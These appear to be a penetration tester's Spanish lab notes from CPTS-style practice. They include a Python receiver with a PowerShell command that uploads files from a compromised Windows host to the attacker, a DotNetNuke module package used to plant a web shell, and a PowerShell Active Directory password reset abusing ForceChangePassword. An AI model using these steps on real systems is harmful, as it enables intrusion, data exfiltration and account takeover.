
## Transferencia de archivos de Windows (upload) --> Linux

```
cat > /tmp/receive.py <<'PY'
from http.server import HTTPServer, BaseHTTPRequestHandler
from urllib.parse import unquote
import os

UPLOAD_DIR = "/tmp/uploads"
os.makedirs(UPLOAD_DIR, exist_ok=True)

class Handler(BaseHTTPRequestHandler):
    def do_POST(self):
        filename = unquote(self.headers.get("X-Filename", "archivo.bin"))
        filename = os.path.basename(filename.replace("\\", "/"))

        if filename in ("", ".", ".."):
            self.send_error(400, "Nombre de archivo invalido")
            return

        filepath = os.path.join(UPLOAD_DIR, filename)
        remaining = int(self.headers.get("Content-Length", 0))

        if remaining <= 0:
            self.send_error(400, "Archivo vacio")
            return

        with open(filepath, "wb") as f:
            while remaining > 0:
                chunk = self.rfile.read(min(65536, remaining))
                if not chunk:
                    break
                f.write(chunk)
                remaining -= len(chunk)

        self.send_response(200 if remaining == 0 else 400)
        self.end_headers()
        self.wfile.write(b"Upload complete" if remaining == 0 else b"Incomplete upload")

        print(f"Archivo recibido: {filepath}", flush=True)

HTTPServer(("172.16.8.120", 8000), Handler).serve_forever()
PY
```

```
python3 /tmp/receive.py
```

```
$file = 'C:\Users\Administrator\Desktop\archivo.zip'
Invoke-WebRequest -Uri 'http://172.16.8.120:8000/' -Method POST -InFile $file -Headers @{'X-Filename'=[IO.Path]::GetFileName($file)} -ContentType 'application/octet-stream' -UseBasicParsing
```

```
ls -lh /tmp/uploads/
```

## Exploit DNN

View.ascx

![[Pasted image 20261010153746.png]]


ExecutionTest.dnn

```
catnp ExecutionTest.dnn
<?xml version="1.0" encoding="utf-8"?>
<dotnetnuke type="Package" version="5.0">
  <packages>
    <package name="CPTS.ExecutionTest" type="Module" version="01.00.00">
      <friendlyName>CPTS Execution Test</friendlyName>
      <description>ASP.NET execution identity test</description>

      <components>
        <component type="Module">
          <desktopModule>
            <moduleName>CPTS Execution Test</moduleName>
            <foldername>CPTSExecutionTest</foldername>
            <businessControllerClass />
            <supportedFeatures />

            <moduleDefinitions>
              <moduleDefinition>
                <friendlyName>CPTS Execution Test</friendlyName>
                <defaultCacheTime>0</defaultCacheTime>

                <moduleControls>
                  <moduleControl>
                    <controlKey />
                    <controlSrc>DesktopModules/CPTSExecutionTest/View.ascx</controlSrc>
                    <supportsPartialRendering>False</supportsPartialRendering>
                    <controlTitle>Execution Test</controlTitle>
                    <controlType>View</controlType>
                    <viewOrder>0</viewOrder>
                  </moduleControl>
                </moduleControls>
              </moduleDefinition>
            </moduleDefinitions>
          </desktopModule>
        </component>

        <component type="File">
          <files>
            <basePath>DesktopModules/CPTSExecutionTest</basePath>
            <file>
              <name>View.ascx</name>
              <sourceFileName>View.ascx</sourceFileName>
            </file>
          </files>
        </component>
      </components>
    </package>
  </packages>
</dotnetnuke>
```



![[Pasted image 20261010143906.png]]



![[Pasted image 20261010145451.png]]

Add pages

![[Pasted image 20261010145636.png]]
![[Pasted image 20261010145725.png]]

Activamos modo edit > Add Module

![[Pasted image 20261010145820.png]]
![[Pasted image 20261010145851.png]]![[Pasted image 20261010145907.png]]


![[Pasted image 20261010151956.png]]

Lo subimos a las extensiones

![[Pasted image 20261010152422.png]]


Lo subimos en el edit mode add

![[Pasted image 20261010153810.png]]

Visitamos: http://172.16.8.20/CPTS-Test?shell=start

Obtenemos la shell

![[Pasted image 20261010153838.png]]


## ForceChangePassword

![[Pasted image 20261013214940.png]]
```
$searcher.Filter = "(&(objectCategory=person)(objectClass=user)(sAMAccountName=ssmalls))"

$result = $searcher.FindOne()

$result.Properties["distinguishedname"]

$newPassword = "Password1!"

$user = $result.GetDirectoryEntry()

$user.Invoke("SetPassword", $newPassword)

$user.CommitChanges()
```

## Sysax FTP Automation

![[Pasted image 20261014134339.png]]
![[Pasted image 20261014134428.png]]
![[Pasted image 20261014165242.png]]
![[Pasted image 20261014165438.png]]
![[Pasted image 20261014165242.png]]
![[Pasted image 20261014141221.png]]

![[Pasted image 20261014141239.png]]![[Pasted image 20261014141259.png]]![[Pasted image 20261014165306.png]]![[Pasted image 20261014165325.png]]![[Pasted image 20261014165345.png]]![[Pasted image 20261014165610.png]]

## Runas

![[Pasted image 20261014170747.png]]

## Generic All

![[Pasted image 20261014171940.png]]
![[Pasted image 20261014172109.png]]